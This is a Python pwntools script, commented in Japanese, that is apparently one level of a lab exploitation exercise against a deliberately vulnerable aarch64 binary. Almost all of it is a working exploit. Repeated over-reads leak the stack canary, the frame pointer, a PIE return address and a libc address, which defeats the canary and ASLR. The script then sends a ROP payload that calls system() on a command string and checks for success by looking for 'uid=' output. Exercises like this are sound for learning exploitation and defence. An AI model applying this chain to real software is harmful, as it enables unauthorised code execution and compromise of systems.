"""read() リークから libc に落として system(cmd)（Lv10）。"""

from .common import *

def main() -> bool:
    """read() から libc を漏らして ret2libc。x86_64 版 Lv3 の「libc に落とす」に相当する。

    1) 257 バイトで canary[1..7] と x29（スタック）を同時に漏らす（13 バイト）
       x29 は main のフレームポインタで、buf = x29 - 280（x29 はログ用に読むだけ）
    2) 272 バイトで x30（PIE）を漏らす
    3) 288 バイトで buf+288（main の保存 x30 = libc の戻り先）を漏らす
    4) gadget_set_x0 で x0=cmd_lv10（.data のコマンド文字列）, x30=system にして system(cmd) を呼ぶ
    """
    elf = ELF(binary("hello_aarch64_read"), checksec=False)
    libc = libc_elf()
    libc_off = libc_ret_offset()
    for attempt in range(1, 21):
        io = process(binary("hello_aarch64_read"), stdout=PIPE)
        try:
            # 1) canary + x29
            io.send(b"A" * 256 + b"\x41")
            leak = recv_leak(io)[257:]
            # 39/40bit VA（5B）と 48bit VA（6B）の両方を受ける
            if len(leak) < 12:
                continue
            canary = b"\x00" + leak[:7]
            # スタック上のバッファを指す必要はない。引数はバイナリ内の文字列（.data の
            # cmd_lv10）を使う。x29 自体は読み捨て、次の x30 まで読む位置合わせを確かめる。
            int.from_bytes(leak[7:13], "little")

            # 2) x30 -> PIE
            io.send(b"A" * 256 + b"\x41" + canary[1:] + b"B" * 8)
            l2 = recv_leak(io)[272:]
            if len(l2) < 5:
                continue
            pie = pie_from_ret(elf, int.from_bytes(l2[:6], "little"))
            if pie & 0xFFF or pie == 0:
                continue

            # 3) buf+288 -> libc
            io.send(b"A" * 256 + b"\x41" + canary[1:] + b"C" * 8 + b"D" * 8 + b"E" * 8)
            l3 = recv_leak(io)[288:]
            if len(l3) < 5:
                continue
            libc_base_val = int.from_bytes(l3[:6], "little") - libc_off
            if libc_base_val & 0xFFF or libc_base_val == 0:
                log.failure(f"libc ベースがページ境界に乗らない（0x{l3.hex()}）。較正オフセット {libc_off:#x} と不一致")
                continue

            # vuln の epilogue 直後の sp は buf+280 で 16 バイト境界に乗っているので、
            # 素の ldp（+16）を使えば system も境界どおりに呼べる。
            win = pie + elf.symbols["gadget_set_x0"]
            cmd_addr = pie + elf.symbols["cmd_lv10"]
            payload = (b"A" * 256 + canary + b"B" * 8 + p64(win)
                       + p64(cmd_addr) + p64(libc_base_val + libc.symbols["system"]))
            log.success(f"canary={canary.hex()} pie={pie:#x} libc={libc_base_val:#x} cmd={cmd_addr:#x} (attempt {attempt})")

            io.send(payload)
            io.shutdown("send")
            out = io.recvall(timeout=5).decode(errors="replace")
            print(out[-OUT_TAIL:])
            # 注意: 判定に台帳の marker（PWNED_LIBC_AARCH64_LV10）は使わない。コマンド文字列は
            # vuln 側が echo するので、payload に marker の文字列が入っていると system が
            # 走っていなくても現れてしまう。id の出力（uid=）で判定する。
            # verify は台帳の marker を見るが、そちらは ${IFS} が展開された形なので echo では出ない。
            return "uid=" in out
        finally:
            io.close()
    log.failure("20 回試しても libc リーク・ret2libc が成立しなかった")
    return False


def run() -> bool:
    """段階を実行して成否を返す。"""
    return main()
